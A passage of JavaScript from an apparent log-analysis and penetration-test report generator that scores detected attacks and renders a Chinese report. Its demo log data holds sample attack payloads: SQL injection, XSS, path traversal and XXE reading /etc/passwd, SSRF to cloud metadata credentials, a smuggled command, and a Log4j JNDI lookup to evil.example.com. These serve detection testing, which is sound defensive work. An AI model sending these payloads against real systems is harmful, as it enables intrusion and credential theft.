        ruleId: id, name: rule.name, type: rule.type, sev: rule.sev,
        status: (rule.aggregate === 'param' || rule.id === 'unauth-admin' || rule.id === 'info-leak') ? '疑似' : '存在',
        count: hits.length, ips, urls, evidence,
        firstTs: hits[0].firstTs || hits[0].ts, lastTs: hits[hits.length - 1].lastTs || hits[hits.length - 1].ts,
        desc: rule.desc, impact: rule.impact, fix: rule.fix, owasp: rule.owasp, cwe: rule.cwe,
        confidence: Math.min(99, 68 + Math.min(30, hits.length * 4))
      };
    }).sort((a, b) => SEV_ORDER.indexOf(a.sev) - SEV_ORDER.indexOf(b.sev) || b.count - a.count);
    state.vulns.forEach((v, i) => { v.no = 'VUL-' + String(i + 1).padStart(3, '0'); });
  }
  function buildChecklist() {
    state.checklist = CHECKLIST.map((row, i) => {
      const ids = Array.isArray(row[3]) ? row[3] : (row[3] ? [row[3]] : []);
      const observable = row[4] !== false && ids.length > 0;
      const related = state.hits.filter((h) => ids.includes(h.ruleId));
      const confirmed = related.some((h) => h.status === 'present');
      let status = !observable ? 'na' : confirmed ? 'present' : (related.length ? 'suspect' : 'absent');
      if (observable && !related.length) status = state.events.length ? 'absent' : 'na';
      return { no: i + 1, category: row[0], scene: row[1], detail: row[2], status, count: related.length };
    });
  }
  function score() {
    let s = state.vulns.reduce((sum, v) => sum + SEV[v.sev].weight, 0);
    const ips = new Set(state.hits.map((h) => h.ip).filter((i) => i && i !== '-'));
    if (ips.size >= 3) s += 5;
    return Math.min(100, s);
  }
  function riskLevel(s) {
    if (s >= 75) return ['严重', 'critical'];
    if (s >= 50) return ['高风险', 'high'];
    if (s >= 25) return ['中风险', 'medium'];
    if (s >= 10) return ['低风险', 'low'];
    return ['可控', 'info'];
  }

  /* ---------- AI 洞察 ---------- */
  function localInsight() {
    if (!state.events.length) return '导入日志后，这里会自动生成攻击画像、攻击链还原与处置建议。可接入兼容 OpenAI 的接口获得大模型深度分析。';
    const s = score(), lvl = riskLevel(s)[0];
    const ips = {};
    state.hits.forEach((h) => { ips[h.ip] = (ips[h.ip] || 0) + 1; });
    const top = Object.keys(ips).sort((a, b) => ips[b] - ips[a]).slice(0, 3);
    const types = {};
    state.vulns.forEach((v) => { types[v.type] = (types[v.type] || 0) + v.count; });
    const topTypes = Object.keys(types).sort((a, b) => types[b] - types[a]).slice(0, 4);
    const present = state.checklist.filter((c) => c.status === 'present').length;
    let out = '';
    out += '【分析摘要】\n共归一化 ' + fmt(state.events.length) + ' 条日志，命中 ' + fmt(state.hits.length) + ' 条安全事件，聚合出 ' + state.vulns.length + ' 类漏洞；检测矩阵中 ' + present + ' 项判定为"存在"。综合风险评分 ' + s + '/100，风险等级为' + lvl + '。\n';
    out += '\n【攻击画像】\n主要可疑来源：' + (top.length ? top.map((ip) => ip + '（' + ips[ip] + ' 次命中）').join('、') : '未提取到来源 IP') + '。高频攻击手法：' + (topTypes.length ? topTypes.join('、') : '未发现明显攻击类型') + '。';
    if (top.length) out += '\n建议优先对 ' + top[0] + ' 进行访问封禁与溯源分析。';
    const stages = [];
    if (state.vulns.some((v) => ['scanner', 'sensitive-path'].includes(v.ruleId))) stages.push('信息收集（扫描器 / 敏感路径探测）');
    if (state.vulns.some((v) => ['sqli-union', 'sqli-bool', 'xss-script', 'traversal', 'xxe'].includes(v.ruleId))) stages.push('漏洞探测（注入 / 遍历尝试）');
    if (state.vulns.some((v) => ['rce-cmd', 'rce-log4j', 'upload-shell', 'webshell-access', 'framework'].includes(v.ruleId))) stages.push('漏洞利用（代码执行 / WebShell）');
    if (state.vulns.some((v) => ['brute-force', 'weak-cred', 'unauth-admin', 'idor-enum'].includes(v.ruleId))) stages.push('权限获取（口令猜测 / 越权访问）');
    out += '\n\n【攻击链还原】\n' + (stages.length ? stages.map((x, i) => '  ' + (i + 1) + '. ' + x).join('\n') : '  日志中未观察到完整攻击链，仅存在零散异常请求。');
    out += '\n\n【处置建议】\n';
    const topV = state.vulns.slice(0, 3);
    if (topV.length) out += topV.map((v, i) => '  ' + (i + 1) + '. ' + v.name + '（' + SEV[v.sev].label + '）：' + v.fix).join('\n');
    else out += '  当前未发现高危证据，建议继续保持日志采集与基线监控。';
    out += '\n\n说明：以上结论由本地规则与关联引擎自动生成，属于辅助研判结果；最终漏洞定性需结合人工复测与业务上下文确认。';
    return out;
  }

  /* ---------- 渲染 ---------- */
  function renderAll() {
    renderDashboard(); renderSources(); renderFindings(); renderVulns(); renderAssessment(); renderReport();
    $('navSources').textContent = state.files.length;
    $('navVulns').textContent = state.vulns.length;
    $('navFindings').textContent = state.checklist.filter((c) => c.status === 'present' || c.status === 'suspect').length;
    $('sideEvents').textContent = fmt(state.events.length);
    $('sideRules').textContent = RULES.length + ' 条';
  }
  function renderDashboard() {
    const s = score(), lvl = riskLevel(s);
    $('kpiFiles').textContent = state.files.length;
    $('kpiLines').textContent = fmt(state.events.length);
    $('kpiEvents').textContent = fmt(state.hits.length);
    $('kpiEventsSub').textContent = state.files.length ? '命中 ' + state.vulns.length + ' 类检测规则' : '命中检测规则';
    $('kpiScore').textContent = state.files.length ? s : '--';
    $('kpiScoreSub').textContent = state.files.length ? '风险等级：' + lvl[0] : '等待日志导入';
    $('kpiScore').style.color = state.files.length ? SEV[lvl[1]].color : '';
    $('aiInsight').textContent = state.aiText;
    // severity donut
    const counts = {};
    SEV_ORDER.forEach((k) => { counts[k] = state.vulns.filter((v) => v.sev === k).length; });
    const total = state.vulns.length || 1, C = 2 * Math.PI * 54;
    let acc = 0, segs = '';
    SEV_ORDER.forEach((k) => {
      if (!counts[k]) return;
      const frac = counts[k] / total, dash = frac * C;
      segs += '<circle cx="70" cy="70" r="54" fill="none" stroke="' + SEV[k].color + '" stroke-width="18" stroke-dasharray="' + (dash - 2) + ' ' + (C - dash + 2) + '" stroke-dashoffset="' + (-acc * C) + '" transform="rotate(-90 70 70)"/>';
      acc += frac;
    });
    $('severityChart').innerHTML = '<svg viewBox="0 0 140 140"><circle cx="70" cy="70" r="54" fill="none" stroke="#edf2f6" stroke-width="18"/>' + segs + '<text x="70" y="66" text-anchor="middle" font-size="25" font-weight="700" fill="#17324d">' + state.vulns.length + '</text><text x="70" y="86" text-anchor="middle" font-size="11" fill="#8ca1b2">漏洞类型</text></svg>';
    $('severityLegend').innerHTML = SEV_ORDER.map((k) => '<span><i style="background:' + SEV[k].color + '"></i>' + SEV[k].label + ' ' + counts[k] + '</span>').join('');
    const types = {};
    state.vulns.forEach((v) => { types[v.type] = (types[v.type] || 0) + v.count; });
    const top = Object.keys(types).sort((a, b) => types[b] - types[a]).slice(0, 6);
    const max = Math.max(1, ...top.map((t) => types[t]));
    $('attackBars').innerHTML = top.length ? top.map((t) => '<div class="bar-row"><span class="truncate" title="' + esc(t) + '">' + esc(t) + '</span><div class="bar-track"><div class="bar-fill" style="width:' + (types[t] / max * 100) + '%"></div></div><b>' + types[t] + '</b></div>').join('') : '<div class="empty">暂无数据</div>';
    const recent = state.hits.slice(-8).reverse();
    $('recentWrap').innerHTML = recent.length ? '<table><thead><tr><th>时间</th><th>来源 IP</th><th>规则 / 类型</th><th>风险</th><th>证据（截断）</th></tr></thead><tbody>' + recent.map((h) => '<tr><td class="mono">' + esc(String(h.ts).slice(0, 24)) + '</td><td class="mono">' + esc(h.ip) + '</td><td>' + esc(h.ruleName) + '<br><span style="color:var(--text-3);font-size:11px">' + esc(h.type) + '</span></td><td><span class="badge ' + h.sev + '">' + SEV[h.sev].label + '</span></td><td class="mono truncate" title="' + esc(h.evidence) + '">' + esc(h.evidence.slice(0, 110)) + '</td></tr>').join('') + '</tbody></table>' : '<div class="empty">暂无检测记录</div>';
  }
  function renderSources() {
    $('sourceSummary').textContent = state.files.length + ' 个文件 / ' + fmt(state.events.length) + ' 条事件';
    $('sourceWrap').innerHTML = state.files.length ? '<table><thead><tr><th>文件名</th><th>识别类型</th><th>解析事件</th><th>时间范围</th><th>来源 IP 数</th><th>操作</th></tr></thead><tbody>' + state.files.map((f, i) => {
      const evs = state.events.filter((e) => e.source === f.name);
      const ips = new Set(evs.map((e) => e.ip).filter(Boolean));
      return '<tr><td><div class="file-name" title="' + esc(f.name) + '">' + esc(f.name) + '</div><span style="font-size:11px;color:var(--text-3)">' + (f.size / 1024).toFixed(1) + ' KB</span></td><td><select class="select" data-file="' + i + '" onchange="window.__setType(this)">' + LOG_TYPES.map((t) => '<option value="' + t + '"' + (t === f.type ? ' selected' : '') + '>' + t + '</option>').join('') + '</select></td><td>' + fmt(evs.length) + '</td><td class="mono">' + esc(String(evs[0] && evs[0].ts || '-').slice(0, 19)) + ' ~ ' + esc(String(evs[evs.length - 1] && evs[evs.length - 1].ts || '-').slice(0, 19)) + '</td><td>' + ips.size + '</td><td><button class="btn sm ghost" onclick="window.__removeFile(' + i + ')">移除</button></td></tr>';
    }).join('') + '</tbody></table>' : '<div class="empty">尚未导入日志。点击右上角「添加日志文件」开始。</div>';
  }
  function renderFindings() {
    const q = ($('findingSearch').value || '').toLowerCase();
    const st = $('findingFilter').value, cat = $('findingCategory').value;
    const cats = [...new Set(state.checklist.map((c) => c.category))];
    const sel = $('findingCategory');
    if (sel.options.length !== cats.length + 1) sel.innerHTML = '<option value="all">全部漏洞类型</option>' + cats.map((c) => '<option value="' + esc(c) + '">' + esc(c) + '</option>').join('');
    const rows = state.checklist.filter((c) => (st === 'all' || c.status === st) && (cat === 'all' || c.category === cat) && (!q || (c.category + c.scene + c.detail).toLowerCase().includes(q)));
    $('findingCount').textContent = '显示 ' + rows.length + ' / ' + state.checklist.length + ' 项';
    const label = { present: '存在', suspect: '疑似', absent: '不存在', na: '不适用' };
    $('findingWrap').innerHTML = rows.length ? '<table><thead><tr><th style="width:36px">#</th><th style="width:110px">漏洞类型</th><th style="width:150px">功能点 / 常见场景</th><th>问题详情</th><th style="width:90px">检测结果</th><th style="width:70px">证据</th></tr></thead><tbody>' + rows.map((c) => '<tr><td class="mono">' + c.no + '</td><td>' + esc(c.category) + '</td><td>' + esc(c.scene) + '</td><td>' + esc(c.detail) + '</td><td><span class="badge ' + c.status + '">' + label[c.status] + '</span></td><td class="mono">' + (c.count || '-') + '</td></tr>').join('') + '</tbody></table>' : '<div class="empty">没有匹配的检测项</div>';
  }
  function renderVulns() {
    const counts = {}; SEV_ORDER.forEach((k) => { counts[k] = state.vulns.filter((v) => v.sev === k).length; });
    $('vulnSummary').innerHTML = SEV_ORDER.map((k) => '<div class="card kpi-card"><div class="label">' + SEV[k].label + '漏洞</div><div class="value" style="color:' + SEV[k].color + '">' + counts[k] + '</div><div class="sub">风险权重 ' + SEV[k].weight + '</div></div>').join('');
    $('vulnList').innerHTML = state.vulns.length ? state.vulns.map((v) => {
      const ev = v.evidence.map((e) => esc(e)).join('\n');
      return '<article class="vuln"><div class="vuln-top"><span class="badge ' + v.sev + '">' + SEV[v.sev].label + '</span><h3>' + esc(v.no) + ' · ' + esc(v.name) + '</h3><span class="badge ' + (v.status === '疑似' ? 'suspect' : 'present') + '">' + v.status + '</span><span class="spacer"></span><span class="tag">' + esc(v.type) + '</span><span class="tag">' + esc(v.owasp) + '</span><span class="tag">' + esc(v.cwe) + '</span></div><div class="vuln-body">' +
        '<div><div class="field-label">命中次数 / 置信度</div><div class="field-value">' + v.count + ' 次 / ' + v.confidence + '%　来源 IP：' + esc(v.ips.slice(0, 5).join('、') || '-') + '</div></div>' +
        '<div><div class="field-label">发现时间</div><div class="field-value mono">' + esc(String(v.firstTs).slice(0, 24)) + (v.lastTs && v.lastTs !== v.firstTs ? ' ~ ' + esc(String(v.lastTs).slice(0, 24)) : '') + '</div></div>' +
        '<div class="full"><div class="field-label">漏洞描述</div><div class="field-value">' + esc(v.desc) + '</div></div>' +
        '<div><div class="field-label">危害影响</div><div class="field-value">' + esc(v.impact) + '</div></div>' +
        '<div><div class="field-label">修复建议</div><div class="field-value">' + esc(v.fix) + '</div></div>' +
        '<div class="full"><div class="field-label">日志证据（最多 6 条）</div><div class="evidence">' + ev + '</div></div>' +
        '</div></article>';
    }).join('') : '<div class="card empty">暂无漏洞证据。导入日志后自动生成。</div>';
  }
  function assessmentText() {
    if (!state.files.length) return '导入日志后自动生成安全状况评估结论。';
    const s = score(), lvl = riskLevel(s);
    const high = state.vulns.filter((v) => ['critical', 'high'].includes(v.sev)).length;
    const mid = state.vulns.filter((v) => v.sev === 'medium').length;
    const low = state.vulns.filter((v) => ['low', 'info'].includes(v.sev)).length;
    let t = '通过对 ' + ($('cfgSystem').value || '待评估系统') + ' 的日志进行自动化安全分析，共发现严重/高危漏洞 ' + high + ' 类、中危漏洞 ' + mid + ' 类、低危及以下问题 ' + low + ' 类，综合风险评分 ' + s + '/100，整体风险等级为「' + lvl[0] + '」。\n\n';
    t += '本次检测覆盖了 ' + state.files.length + ' 份日志文件、' + fmt(state.events.length) + ' 条归一化事件。检测结果仅针对当前日志所覆盖的时间窗口与部署版本有效。';
    t += '由于日志本身无法完整反映前端逻辑、会话状态与业务上下文，部分检测项（如 CSRF、前端校验、逻辑缺陷）标记为"不适用"或"疑似"，需通过人工复测进一步确认。';
    t += '系统代码与攻击技术持续演进，自动化分析无法保证发现全部安全漏洞。建议开发与安全团队参照本报告列出的问题，在全系统范围内排查同类风险，并建立常态化的日志监控与告警机制。';
    return t;
  }
  function renderAssessment() {
    $('assessmentBody').textContent = assessmentText();
    $('cfgPeriod').value = $('cfgPeriod').value || (state.events.length ? (String(state.events[0].ts).slice(0, 19) + ' ~ ' + String(state.events[state.events.length - 1].ts).slice(0, 19)) : '');
  }
  function cfg(id) { return esc($(id).value || '-'); }
  function renderReport() {
    if (!state.files.length) { $('reportPaper').innerHTML = '<div class="empty">请先导入日志，系统会自动生成完整报告。</div>'; return; }
    const s = score(), lvl = riskLevel(s);
    const now = new Date().toLocaleDateString('zh-CN');
    const sevCount = SEV_ORDER.map((k) => [k, state.vulns.filter((v) => v.sev === k).length]);
    const flow = ['测试流程授权', '信息搜集与整理', '应用漏洞测试与日志取证', '结合测试结果进行广度与深度分析', '对新增线索开展下一轮测试', '危害总结与报告输出'];
    let h = '';
    h += '<div class="report-cover"><div class="rc-mark"><svg viewBox="0 0 24 24" width="30" height="30" fill="none" stroke="currentColor" stroke-width="1.7"><path d="M12 2 4 5v6c0 5 3.4 9.4 8 11 4.6-1.6 8-6 8-11V5l-8-3Z"/><path d="m9 12 2 2 4-4"/></svg></div><h1>' + cfg('cfgSystem') + '</h1><h2>安全测试报告</h2><div class="rc-meta"><div>报告编号：LS-' + new Date().getFullYear() + '-' + String(state.vulns.length).padStart(3, '0') + '</div><div>测试人员：' + cfg('cfgTester') + '</div><div>系统类型：' + cfg('cfgSystemType') + '</div><div>风险等级：' + lvl[0] + '</div></div><div class="rc-date">' + now + '</div></div>';
    h += '<div class="report-toc"><h2>目录</h2><ol><li>安全评测概述</li><li>测试范围与环境</li><li>检测详情</li><li>漏洞详情</li><li>安全状况评估</li></ol></div>';
    h += '<section class="report-section"><h2>1. 安全评测概述</h2><p>本次安全检测由 LogSentinel 自动化日志分析引擎完成。系统对导入的多源日志进行归一化、攻击特征匹配与关联分析，模拟真实攻击者的探测与利用路径，以发现目标系统中存在的安全漏洞与隐患。</p><h3>1.1 测试流程</h3><ol>' + flow.map((f) => '<li>' + f + '</li>').join('') + '</ol><h3>1.2 测试人员</h3>' + tableHtml(['姓名 / 角色', '联系方式', '出口 IP', '备注'], [[cfg('cfgTester'), '本地分析引擎', '由日志来源 IP 归纳', '日志取证与漏洞分析']]) + '<h3>1.3 测试风险管理</h3><p><b>测试时间规划：</b>本次为日志离线分析，不对目标系统发起主动请求，不存在业务高峰干扰问题。</p><p><b>流程监控制度：</b>分析过程全部在本机浏览器内完成，原始日志不上传外部服务；涉及敏感字段的证据在报告中按需展示。</p><p><b>测试工具使用：</b>使用本地规则引擎与可选的大模型接口进行研判，未使用拒绝服务类或破坏性测试手段。</p><h3>1.4 检测漏洞类型与参考标准</h3><p>参考标准：' + cfg('cfgStandard') + '。</p>' + tableHtml(['漏洞类型', '检测方法', '漏洞危害'], RULES.slice(0, 16).map((r) => [r.type, r.desc, r.impact])) + '</section>';
    const scopeIps = [...new Set(state.events.map((e) => e.ip).filter(Boolean))];
    h += '<section class="report-section"><h2>2. 测试范围与环境</h2><p>本次分析的日志来源与系统基本信息如下：</p>' + tableHtml(['项目', '内容'], [['系统名称', cfg('cfgSystem')], ['系统类型', cfg('cfgSystemType')], ['IP / 域名 / 端口', cfg('cfgScope')], ['测试账号', '不适用（日志离线分析）'], ['测试周期', cfg('cfgPeriod')], ['日志文件数', state.files.length + ' 个'], ['归一化事件', fmt(state.events.length) + ' 条'], ['主要来源 IP', scopeIps.slice(0, 12).join('、') || '-']]) + '<h3>2.1 日志文件清单</h3>' + tableHtml(['文件名', '类型', '事件数'], state.files.map((f) => [f.name, f.type, fmt(state.events.filter((e) => e.source === f.name).length)])) + '</section>';
    const lab = { present: '存在', suspect: '疑似', absent: '不存在', na: '不适用' };
    h += '<section class="report-section"><h2>3. 检测详情</h2><h3>3.1 检测结果</h3><p>检测结果分为存在、疑似、不存在与不适用四类，共 ' + state.checklist.length + ' 个检测点。</p>' + tableHtml(['编号', '漏洞类型', '功能点 / 常见场景', '问题详情', '检测结果'], state.checklist.map((c) => [c.no, c.category, c.scene, c.detail, '<span class="badge ' + c.status + '">' + lab[c.status] + '</span>'])) + '</section>';
    h += '<section class="report-section"><h2>4. 漏洞详情</h2>' + (state.vulns.length ? state.vulns.map((v) => '<h3>' + v.no + ' · ' + esc(v.name) + '　<span class="badge ' + v.sev + '">' + SEV[v.sev].label + '</span></h3>' + tableHtml(['字段', '内容'], [['漏洞类型', v.type], ['检测结果', v.status], ['命中次数', v.count + ' 次'], ['置信度', v.confidence + '%'], ['来源 IP', v.ips.slice(0, 8).join('、') || '-'], ['发现时间', String(v.firstTs).slice(0, 30)], ['关联标准', v.owasp + ' / ' + v.cwe], ['漏洞描述', v.desc], ['危害影响', v.impact], ['修复建议', v.fix]]) + '<p class="field-label">日志证据</p><div class="evidence">' + v.evidence.map(esc).join('\n') + '</div>').join('') : '<p>未发现可确认的漏洞证据。</p>') + '</section>';
    h += '<section class="report-section"><h2>5. 安全状况评估</h2><div class="report-score"><div class="big" style="color:' + SEV[lvl[1]].color + '">' + s + '</div><div><b>综合风险评分：' + lvl[0] + '</b><br><span style="font-size:12px;color:var(--text-2)">严重 ' + sevCount[0][1] + ' · 高危 ' + sevCount[1][1] + ' · 中危 ' + sevCount[2][1] + ' · 低危 ' + sevCount[3][1] + ' · 信息 ' + sevCount[4][1] + '</span></div></div>' + assessmentText().split('\n\n').map((p) => '<p>' + esc(p).replace(/\n/g, '<br>') + '</p>').join('') + '<div class="report-note">本报告由 LogSentinel 基于所提供日志自动生成，结论仅针对当前日志覆盖的时间窗口与系统版本有效。自动化分析存在局限，正式对外报告建议结合人工复测结果共同确认。</div></section>';
    h += '<div class="report-footer">LogSentinel · AI 日志分析与渗透测试报告生成系统　|　生成时间：' + new Date().toLocaleString('zh-CN') + '</div>';
    $('reportPaper').innerHTML = h;
    state.reportHTML = h;
  }
  function tableHtml(headers, rows) {
    return '<div class="table-wrap"><table><thead><tr>' + headers.map((x) => '<th>' + x + '</th>').join('') + '</tr></thead><tbody>' + rows.map((r) => '<tr>' + r.map((c) => '<td>' + c + '</td>').join('') + '</tr>').join('') + '</tbody></table></div>';
  }

  /* ---------- 交互 ---------- */
  function switchView(v) {
    document.querySelectorAll('.nav-item').forEach((b) => b.classList.toggle('active', b.dataset.view === v));
    document.querySelectorAll('.view').forEach((s) => s.classList.toggle('active', s.id === 'view-' + v));
    document.querySelector('.main').scrollTop = 0;
  }
  function setProgress(pct, text) {
    $('progressWrap').classList.remove('hidden');
    $('progressBar').style.width = pct + '%';
    $('progressPct').textContent = pct + '%';
    if (text) $('progressText').textContent = text;
  }
  async function ingest(files) {
    if (!files || !files.length) return;
    state.analyzing = true;
    const list = Array.from(files);
    setProgress(5, '读取 ' + list.length + ' 个文件…');
    let done = 0;
    for (const f of list) {
      const text = await f.text();
      const parsed = parseContent(f.name, text, 'auto');
      state.files.push({ name: f.name, size: f.size, type: parsed.type, content: text });
      state.events.push(...parsed.events);
      done++;
      setProgress(Math.round(5 + done / list.length * 70), '解析 ' + f.name + '（' + fmt(parsed.events.length) + ' 条事件）');
      await new Promise((r) => setTimeout(r, 25));
    }
    setProgress(80, '运行检测规则与关联分析…');
    await new Promise((r) => setTimeout(r, 120));
    analyze();
    setProgress(100, '分析完成');
    setTimeout(() => $('progressWrap').classList.add('hidden'), 1400);
    state.analyzing = false;
    toast('分析完成：' + fmt(state.events.length) + ' 条事件，' + state.vulns.length + ' 类漏洞', 'ok');
    switchView('dashboard');
  }
  function reparseFile(idx, type) {
    const f = state.files[idx];
    if (!f) return;
    const parsed = parseContent(f.name, f.content, type);
    f.type = parsed.type;
    state.events = [];
    state.files.forEach((x) => state.events.push(...parseContent(x.name, x.content, x.type).events));
    analyze();
    toast(f.name + ' 已按 ' + type + ' 重新解析');
  }
  function removeFile(idx) {
    state.files.splice(idx, 1);
    state.events = [];
    state.files.forEach((x) => state.events.push(...parseContent(x.name, x.content, x.type).events));
    analyze();
    toast('已移除日志文件');
  }
  function loadDemo() {
    const demo = demoLogs();
    state.files = []; state.events = [];
    demo.forEach((d) => {
      const p = parseContent(d.name, d.content, 'auto');
      state.files.push({ name: d.name, size: d.content.length, type: p.type, content: d.content });
      state.events.push(...p.events);
    });
    analyze();
    toast('示例攻击日志已加载：' + demo.length + ' 个文件', 'ok');
    switchView('dashboard');
  }
  function reportWord() {
    if (!state.reportHTML) { toast('请先生成报告', 'error'); return; }
    const css = 'body{font-family:"Microsoft YaHei",sans-serif;color:#243b53;font-size:12pt}h1,h2{color:#0d9488}table{border-collapse:collapse;width:100%;font-size:9pt}th,td{border:1px solid #ccd8e0;padding:5px;text-align:left}th{background:#eef5f8}.evidence{font-family:Consolas,monospace;font-size:8pt;background:#f7fafc;padding:8px;white-space:pre-wrap}.badge{padding:2px 6px;border-radius:8px;background:#eef5f8}.report-cover{text-align:center;padding:80px 0}.report-section{page-break-inside:avoid}';
    const html = '<html xmlns:o="urn:schemas-microsoft-com:office:office" xmlns:w="urn:schemas-microsoft-com:office:word"><head><meta charset="utf-8"><style>' + css + '</style></head><body>' + state.reportHTML + '</body></html>';
    download('渗透测试报告_' + ($('cfgSystem').value || '系统') + '.doc', html, 'application/msword;charset=utf-8');
    toast('Word 报告已导出', 'ok');
  }
  async function callLLM() {
    const { url, key, model } = state.llm;
    if (!url || !key || !model) { toast('请先在设置中配置接口地址、API Key 与模型', 'error'); $('settingsMask').classList.add('show'); return; }
    if (!state.events.length) { toast('请先导入日志', 'error'); return; }
    const brief = {
      events: state.events.length, hits: state.hits.length, score: score(),
      vulnerabilities: state.vulns.map((v) => ({ name: v.name, severity: v.sev, count: v.count, ips: v.ips, description: v.desc, fix: v.fix })),
      evidence: state.hits.slice(0, 25).map((h) => h.evidence.slice(0, 300))
    };
    $('aiInsight').textContent = '正在调用大模型分析';
    $('aiInsight').classList.add('loading-dots');
    try {
      const res = await fetch(url, { method: 'POST', headers: { 'Content-Type': 'application/json', 'Authorization': 'Bearer ' + key }, body: JSON.stringify({ model, messages: [
        { role: 'system', content: '你是资深渗透测试专家。基于给定的日志检测摘要，输出中文分析报告，包含：分析摘要、攻击画像、攻击链还原、风险判断、优先处置建议。不要编造未给出的事实。' },
        { role: 'user', content: JSON.stringify(brief) }
      ], temperature: 0.3 }) });
      if (!res.ok) throw new Error('HTTP ' + res.status);
      const data = await res.json();
      const text = data.choices && data.choices[0] && data.choices[0].message && data.choices[0].message.content;
      if (!text) throw new Error('响应中没有内容');
      state.aiText = text; $('aiModeLabel').textContent = '大模型深度分析';
      toast('大模型分析完成', 'ok');
    } catch (e) {
      toast('大模型调用失败：' + e.message + '（可能是跨域限制或网络问题）', 'error');
      state.aiText = localInsight();
    } finally {
      $('aiInsight').classList.remove('loading-dots');
      $('aiInsight').textContent = state.aiText;
    }
  }

  function demoLogs() {
    const access = [
      '203.0.113.77 - - [04/Dec/2026:09:12:03 +0800] "GET / HTTP/1.1" 200 2326 "-" "Mozilla/5.0"',
      '203.0.113.77 - - [04/Dec/2026:09:12:05 +0800] "GET /?id=1%27%20union%20select%20username,password%20from%20users-- HTTP/1.1" 200 1820 "-" "Mozilla/5.0"',
      '203.0.113.77 - - [04/Dec/2026:09:12:09 +0800] "GET /?id=1%27%20and%201=1-- HTTP/1.1" 200 1801 "-" "Mozilla/5.0"',
      '203.0.113.77 - - [04/Dec/2026:09:12:14 +0800] "GET /search?q=%3Cscript%3Ealert(1)%3C/script%3E HTTP/1.1" 200 1799 "-" "Mozilla/5.0"',
      '203.0.113.77 - - [04/Dec/2026:09:12:18 +0800] "GET /search?q=%3Cimg%20src=x%20onerror=alert(1)%3E HTTP/1.1" 200 1802 "-" "Mozilla/5.0"',
      '198.51.100.23 - - [04/Dec/2026:09:15:02 +0800] "GET /download?file=../../../../etc/passwd HTTP/1.1" 200 1204 "-" "python-requests/2.31"',
      '198.51.100.23 - - [04/Dec/2026:09:15:07 +0800] "GET /download?file=..%2f..%2f..%2fetc%2fpasswd HTTP/1.1" 200 1204 "-" "python-requests/2.31"',
      '198.51.100.23 - - [04/Dec/2026:09:16:31 +0800] "GET /fetch?url=http://169.254.169.254/latest/meta-data/iam/security-credentials/ HTTP/1.1" 500 312 "-" "python-requests/2.31"',
      '198.51.100.23 - - [04/Dec/2026:09:17:02 +0800] "GET /proxy?url=http://127.0.0.1:6379/ HTTP/1.1" 403 208 "-" "python-requests/2.31"',
      '192.0.2.44 - - [04/Dec/2026:09:20:11 +0800] "GET /.git/config HTTP/1.1" 404 198 "-" "Mozilla/5.0"',
      '192.0.2.44 - - [04/Dec/2026:09:20:12 +0800] "GET /.env HTTP/1.1" 403 182 "-" "Mozilla/5.0"',
      '192.0.2.44 - - [04/Dec/2026:09:20:15 +0800] "GET /actuator/env HTTP/1.1" 200 3800 "-" "Mozilla/5.0"',
      '192.0.2.44 - - [04/Dec/2026:09:21:00 +0800] "GET /admin/login HTTP/1.1" 200 900 "-" "Mozilla/5.0"',
      '192.0.2.44 - - [04/Dec/2026:09:22:30 +0800] "GET /api/user/1 HTTP/1.1" 200 410 "-" "Mozilla/5.0"',
      '192.0.2.44 - - [04/Dec/2026:09:22:31 +0800] "GET /api/user/2 HTTP/1.1" 200 412 "-" "Mozilla/5.0"',
      '192.0.2.44 - - [04/Dec/2026:09:22:32 +0800] "GET /api/user/3 HTTP/1.1" 200 409 "-" "Mozilla/5.0"',
      '192.0.2.44 - - [04/Dec/2026:09:22:33 +0800] "GET /api/user/4 HTTP/1.1" 200 411 "-" "Mozilla/5.0"',
      '192.0.2.44 - - [04/Dec/2026:09:22:34 +0800] "GET /api/user/5 HTTP/1.1" 200 408 "-" "Mozilla/5.0"',
      '192.0.2.44 - - [04/Dec/2026:09:22:35 +0800] "GET /api/user/6 HTTP/1.1" 200 410 "-" "Mozilla/5.0"',
      '192.0.2.44 - - [04/Dec/2026:09:22:36 +0800] "GET /api/user/7 HTTP/1.1" 200 409 "-" "Mozilla/5.0"',
      '192.0.2.44 - - [04/Dec/2026:09:22:37 +0800] "GET /api/user/8 HTTP/1.1" 200 411 "-" "Mozilla/5.0"',
      '192.0.2.44 - - [04/Dec/2026:09:22:38 +0800] "GET /api/user/9 HTTP/1.1" 200 410 "-" "Mozilla/5.0"',
      '192.0.2.44 - - [04/Dec/2026:09:24:01 +0800] "POST /upload HTTP/1.1" 200 620 "-" "Mozilla/5.0"',
      '203.0.113.77 - - [04/Dec/2026:09:26:40 +0800] "GET /struts2/showcase.action HTTP/1.1" 404 210 "-" "sqlmap/1.7"',
      '203.0.113.77 - - [04/Dec/2026:09:27:10 +0800] "GET /shell.php?cmd=whoami HTTP/1.1" 404 198 "-" "Mozilla/5.0"'
    ];
    const auth = [
      'Dec 4 09:30:01 srv01 sshd[1201]: Failed password for invalid user admin from 203.0.113.77 port 54321 ssh2',
      'Dec 4 09:30:03 srv01 sshd[1202]: Failed password for invalid user root from 203.0.113.77 port 54322 ssh2',
      'Dec 4 09:30:05 srv01 sshd[1203]: Failed password for invalid user admin from 203.0.113.77 port 54323 ssh2',
      'Dec 4 09:30:07 srv01 sshd[1204]: Failed password for invalid user test from 203.0.113.77 port 54324 ssh2',
      'Dec 4 09:30:09 srv01 sshd[1205]: Failed password for invalid user oracle from 203.0.113.77 port 54325 ssh2',
      'Dec 4 09:30:11 srv01 sshd[1206]: Failed password for invalid user admin from 203.0.113.77 port 54326 ssh2',
      'Dec 4 09:31:02 srv01 sshd[1210]: Accepted password for admin from 10.0.0.8 port 40000 ssh2',
      'Dec 4 09:32:15 srv01 sshd[1211]: Failed password for invalid user guest from 198.51.100.23 port 50001 ssh2'
    ];
    const waf = [
      JSON.stringify({ timestamp: '2026-12-04T09:35:12+08:00', srcip: '203.0.113.77', url: '/api/export', method: 'POST', payload: 'filename="report.jsp"; whoami', rule: 'RCE-CMD-001', status: 403 }),
      JSON.stringify({ timestamp: '2026-12-04T09:35:40+08:00', srcip: '203.0.113.77', url: '/login', method: 'POST', payload: 'username=${jndi:ldap://evil.example.com/a}', rule: 'LOG4J-002', status: 403 }),
      JSON.stringify({ timestamp: '2026-12-04T09:36:11+08:00', srcip: '198.51.100.23', url: '/xml/import', method: 'POST', payload: '<!DOCTYPE foo [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]>', rule: 'XXE-003', status: 403 }),
